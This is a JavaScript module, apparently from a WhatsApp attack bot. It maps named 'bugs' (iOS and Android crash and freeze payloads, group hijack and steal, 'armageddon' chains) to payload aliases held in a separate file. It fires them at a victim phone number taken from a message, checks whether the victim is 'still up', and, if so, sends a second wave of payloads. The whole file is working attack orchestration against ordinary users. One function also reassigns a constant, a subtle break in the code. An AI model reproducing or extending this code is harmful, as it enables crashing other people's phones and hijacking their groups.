// UPGRADE4
// UPGRADE3
// ⛧ DEMON CORE — MULTI-VECTOR ENGINE ⛧
// Each old bot bug fires additional demon payloads in parallel.

// UPGRADE2
const MULTI = {
  'android-bomb':       ['proto5', 'proto6', 'proto7', 'protobomb'],
  'android-ghost':      ['xaudio', 'xvid'],
  'android-ghosttext':  ['sticker-1'],
  'blank-crash':        ['freeze', 'sticker-bomb'],
  'blank-freeze':       ['xaudio', 'xvid'],
  'blank-list':         ['triple-list'],
  'ios-crash':          ['ios-spoof', 'ios-location'],
  'ios-delay':          ['doc-bomb', 'protobomb'],
  'ios-freeze':         ['freeze', 'location-bomb'],
  'ios-hollow':         ['null-bomb', 'button-bomb'],
  'ios-poll':           ['carousel-broadcast', 'carousel-quoted'],
  'ios-vanish':         ['ai-spoof', 'preport-doc'],
  'group-hijack':       ['group-steal', 'group-hijack-steal', 'group-crash'],
  'group-haunt':        ['group-presence', 'group-watch'],
  'group-lock':         ['target-lock'],
  'group-crash':        ['channel-crash'],
  'sticker-bomb':       ['sticker-1', 'sticker-2'],
  'null-bomb':          ['button-bomb'],
  'carousel':           ['carousel-quoted'],
  'call-bomb':          ['proto5', 'proto6', 'proto7'],
  'dual-strike':        ['dual-media', 'dual-proto', 'dual-sticker', 'radiation', 'interactive-storm'],
  'triple-blast':       ['proto5', 'proto6', 'proto7'],
  'mega':               ['apocalypse', 'ultra-stack', 'combo-kill'],
  'armageddon':         ['chain-delay', 'chain-invis', 'chain-blank', 'chain-fc', 'chain-media', 'chain-carousel', 'chain-ios', 'chain-group', 'chain-armageddon'],
  'blank-perma': ['proto5','proto6','proto7','protobomb','xaudio','xvid','sticker-1','sticker-2','freeze'],
  'android-perma': ['proto5','proto6','proto7','protobomb','xaudio','xvid','sticker-1','sticker-2','freeze','sticker-v1','carousel-broadcast','carousel-quoted'],
  'ios-perma': ['doc-bomb','protobomb','ios-spoof','ios-location','carousel-broadcast','carousel-quoted','null-bomb','button-bomb','triple-list'],
  'group-perma': ['group-steal','group-hijack-steal','group-crash','channel-crash','target-lock','group-presence','group-watch'],
  'poll-bomb':     ['poll-bomb'],
  'album-bomb':    ['album-bomb'],
  'edit-storm':    ['edit-storm'],
  'location-trap': ['location-trap']
};

const SPINE = ['proto5','proto6','proto7','protobomb'];
function spineFirst(arr) { return [...arr.filter(v => SPINE.includes(v)), ...arr.filter(v => !SPINE.includes(v))]; }
let _pCache = null;
let _missingAliasLogged = false;
if (typeof setImmediate === 'function') setImmediate(() => {
  try {
    const r = verifyAliases();
    if (r && r.missing > 0) console.log('[mv] ALIAS VERIFY: ' + r.missing + '/' + r.total + ' DEAD → ' + r.missingList.join(', '));
  } catch {}
});
function _checkMissingAliases() {
  if (_missingAliasLogged || !_pCache) return;
  _missingAliasLogged = true;
  const needed = new Set();
  for (const arr of Object.values(MULTI)) arr.forEach(v => needed.add('demon.' + v));
  for (const arr of Object.values(EXTRA_VECTORS || {})) arr.forEach(v => needed.add('demon.' + v));
  const missing = [...needed].filter(a => !_pCache.PAYLOAD_ALIASES?.[a] && !_pCache.DOUBLE_PAIRS?.[a]);
  if (missing.length) console.log('[mv] WARN missing aliases (' + missing.length + '):', missing.slice(0, 10).join(', '));
}
const _errLog = require('path').join(__dirname, 'mv-errors.log');
function _logErr(msg) {
  try { require('fs').appendFileSync(_errLog, '[' + new Date().toISOString() + '] ' + msg + '\n'); } catch {}
}
function getP(sock) {
  if (!_pCache) {
    try { _pCache = require('./demon-payloads.js')(() => sock); }
    catch (e) { console.error('[mv] payloads:', e.message); return null; }
  }
  _checkMissingAliases();
  return _pCache;
}

async function fireMulti(sock, bugName, args, msg, onProgress) {
  const vecs = MULTI[bugName];
  if (!vecs || !vecs.length) return;
  let num = '';
  if (Array.isArray(args) && args[0]) num = String(args[0]).replace(/\D/g, '');
  if (!num && msg && msg.message && msg.message.extendedTextMessage && msg.message.extendedTextMessage.contextInfo) {
    num = String(msg.message.extendedTextMessage.contextInfo.participant || '').replace(/\D/g, '');
  }
  if (num.length < 8 || num.length > 15) return;
  const target = num + '@s.whatsapp.net';
  const P = getP(sock);
  if (!P) return;
  const _total = vecs.length;
  let _done = 0;
  for (const v of vecs) {
    const alias = 'demon.' + v;
    try {
      if (P.DOUBLE_PAIRS && P.DOUBLE_PAIRS[alias]) {
        await Promise.allSettled(P.DOUBLE_PAIRS[alias].map(fn => fn(target)));
      } else if (P.PAYLOAD_ALIASES && P.PAYLOAD_ALIASES[alias]) {
        await P.PAYLOAD_ALIASES[alias](target).catch(() => null);
      }
      _done++;
      if (onProgress) { try { await onProgress(_done, _total); } catch (e) {} }
    } catch (e) { console.error('[mv] ' + bugName + ' sub ' + v + ' err:', e.message); }
    await new Promise(r => setTimeout(r, 300));
  }
  console.log('[mv] ' + bugName + ' → ' + target + ' fired ' + _done + '/' + _total);
}


let _modesCache = null;
function getMode(bugName) {
  if (!_modesCache) { try { _modesCache = JSON.parse(require('fs').readFileSync(require('path').join(__dirname, 'bug-modes.json'), 'utf8')); } catch { _modesCache = {}; } }
  return _modesCache[bugName] || { mode: 'CLOSE', color: '🔴', restart_only: false, note: 'default' };
}
function listModes() { if (!_modesCache) getMode('x'); return _modesCache; }

// v8: extra redundancy vectors — always try these if first pass doesn't land
const EXTRA_VECTORS = {
  'android-bomb':       ['xaudio', 'xvid', 'sticker-1', 'sticker-2', 'proto5', 'proto6', 'proto7'],
  'android-ghost':      ['proto5', 'proto6', 'sticker-1'],
  'android-ghosttext':  ['proto5', 'proto6', 'proto7', 'protobomb'],
  'blank-crash':        ['proto5', 'proto6', 'null-bomb', 'button-bomb'],
  'blank-freeze':       ['proto5', 'sticker-1', 'sticker-2'],
  'blank-list':         ['button-bomb', 'null-bomb', 'triple-list'],
  'ios-crash':          ['doc-bomb', 'protobomb', 'carousel-quoted'],
  'ios-delay':          ['doc-bomb', 'protobomb', 'carousel-quoted', 'location-bomb'],
  'ios-freeze':         ['carousel-broadcast', 'carousel-quoted', 'null-bomb'],
  'ios-hollow':         ['doc-bomb', 'protobomb', 'triple-list'],
  'ios-poll':           ['carousel-broadcast', 'carousel-quoted', 'doc-bomb'],
  'ios-vanish':         ['doc-bomb', 'protobomb', 'carousel-quoted'],
  'group-hijack':       ['group-steal', 'group-hijack-steal', 'group-crash', 'channel-crash'],
  'group-haunt':        ['group-presence', 'group-watch', 'group-crash', 'channel-crash'],
  'group-lock':         ['target-lock', 'group-crash', 'channel-crash'],
  'group-crash':        ['channel-crash', 'group-steal'],
  'sticker-bomb':       ['sticker-1', 'sticker-2', 'sticker-bomb'],
  'null-bomb':          ['button-bomb', 'triple-list', 'button-bomb'],
  'carousel':           ['carousel-broadcast', 'carousel-quoted', 'button-bomb'],
  'call-bomb':          ['proto5', 'proto6', 'proto7', 'protobomb', 'xaudio'],
  'dual-strike':        ['dual-media', 'dual-proto', 'dual-sticker', 'radiation', 'interactive-storm', 'null-bomb', 'button-bomb'],
  'triple-blast':       ['proto5', 'proto6', 'proto7', 'protobomb'],
  'mega':               ['apocalypse', 'ultra-stack', 'combo-kill', 'armageddon'],
  'armageddon':         ['chain-delay', 'chain-invis', 'chain-blank', 'chain-fc', 'chain-media', 'chain-carousel', 'chain-ios', 'chain-group', 'chain-armageddon', 'mega'],
  'blank-perma': ['proto5','proto6','proto7','protobomb','xaudio','xvid','sticker-1','sticker-2','freeze', 'carousel-broadcast', 'null-bomb', 'button-bomb'],
  'android-perma': ['proto5','proto6','proto7','protobomb','xaudio','xvid','sticker-1','sticker-2','freeze','bulldozer','combo2','combo3', 'carousel-broadcast', 'null-bomb', 'button-bomb'],
  'ios-perma': ['doc-bomb','protobomb','ios-spoof','ios-location','carousel-broadcast','carousel-quoted','null-bomb','button-bomb','triple-list', 'carousel-broadcast', 'null-bomb', 'button-bomb'],
  'group-perma': ['group-steal','group-hijack-steal','group-crash','channel-crash','target-lock','group-presence','group-watch', 'carousel-broadcast', 'null-bomb', 'button-bomb'],
  'poll-bomb':     ['poll-bomb', 'proto5', 'null-bomb'],
  'album-bomb':    ['album-bomb', 'sticker-1', 'proto6'],
  'edit-storm':    ['edit-storm', 'proto7', 'button-bomb'],
  'location-trap': ['location-trap', 'proto5', 'protobomb']
};

async function isTargetStillUp(sock, targetNum) {
  try {
    const jid = targetNum + '@s.whatsapp.net';
    const res = await sock.onWhatsApp(jid);
    if (!Array.isArray(res) || res.length === 0) return false;
    const hit = res.find(r => (r.jid || '').startsWith(targetNum));
    if (!hit || hit.exists === false) return false;
    return true;
  } catch { return true; } // if probe errors, assume still up (don't false-positive)
}

async function fireOne(sock, target, vec) {
  const P = getP(sock);
  if (!P) return false;
  const alias = 'demon.' + vec;
  try {
    if (P.DOUBLE_PAIRS && P.DOUBLE_PAIRS[alias]) {
      await Promise.allSettled(P.DOUBLE_PAIRS[alias].map(fn => fn(target)));
      return true;
    }
    if (P.PAYLOAD_ALIASES && P.PAYLOAD_ALIASES[alias]) {
      await P.PAYLOAD_ALIASES[alias](target).catch(() => null);
      return true;
    }
  } catch (e) { _logErr('fireOne ' + vec + ': ' + e.message); return false; }
  return false;
}

async function fireMultiWithRetry(sock, bugName, args, msg, onProgress) {
  const vecs = spineFirst(MULTI[bugName] || []);
  const extras = spineFirst(EXTRA_VECTORS[bugName] || []);
  let num = '';
  if (Array.isArray(args) && args[0]) num = String(args[0]).replace(/\D/g, '');
  if (!num && msg && msg.message && msg.message.extendedTextMessage && msg.message.extendedTextMessage.contextInfo) {
    num = String(msg.message.extendedTextMessage.contextInfo.participant || '').replace(/\D/g, '');
  }
  if (num.length < 8 || num.length > 15) return { fired: 0, total: 0, still_up: true };
  if (!vecs.length) {
    console.log('[mv] WARN unknown bugId '+bugName+' → default spine');
    vecs = spineFirst(['proto5','proto6','proto7','protobomb']);
  }
  const target = num + '@s.whatsapp.net';

  // Pass 1 — primary vectors
  let done = 0, total = vecs.length;
  for (const v of vecs) {
    await fireOne(sock, target, v);
    done++;
    if (onProgress) { try { await onProgress(done, total, 'primary'); } catch (e) {} }
    await new Promise(r => setTimeout(r, 300));
  }

  // Check if target went down
  await new Promise(r => setTimeout(r, 2500));
  const stillUp = await isTargetStillUp(sock, num);

  // Pass 2 — redundancy if target still up
  if (stillUp && extras.length) {
    let edone = 0, etotal = extras.length;
    for (const v of extras) {
      await fireOne(sock, target, v);
      edone++;
      if (onProgress) { try { await onProgress(done + edone, total + etotal, 'redundancy'); } catch (e) {} }
      await new Promise(r => setTimeout(r, 400));
    }
    await new Promise(r => setTimeout(r, 2500));
    const stillUp2 = await isTargetStillUp(sock, num);
    return { fired: done + edone, total: total + etotal, still_up: stillUp2 };
  }

  return { fired: done, total, still_up: stillUp };
}
function verifyAliases() {
  const P = getP(null);
  if (!P) return { error: 'payloads unavailable' };
  const needed = new Set();
  for (const arr of Object.values(MULTI)) arr.forEach(v => needed.add('demon.' + v));
  for (const arr of Object.values(EXTRA_VECTORS)) arr.forEach(v => needed.add('demon.' + v));
  const resolved = [], missing = [];
  for (const alias of needed) {
    if ((P.PAYLOAD_ALIASES && P.PAYLOAD_ALIASES[alias]) || (P.DOUBLE_PAIRS && P.DOUBLE_PAIRS[alias])) resolved.push(alias);
    else missing.push(alias);
  }
  return { total: needed.size, resolved: resolved.length, missing: missing.length, missingList: missing };
}
module.exports = { verifyAliases,  MULTI, EXTRA_VECTORS, fireMulti, fireMultiWithRetry, isTargetStillUp, getMode, listModes };
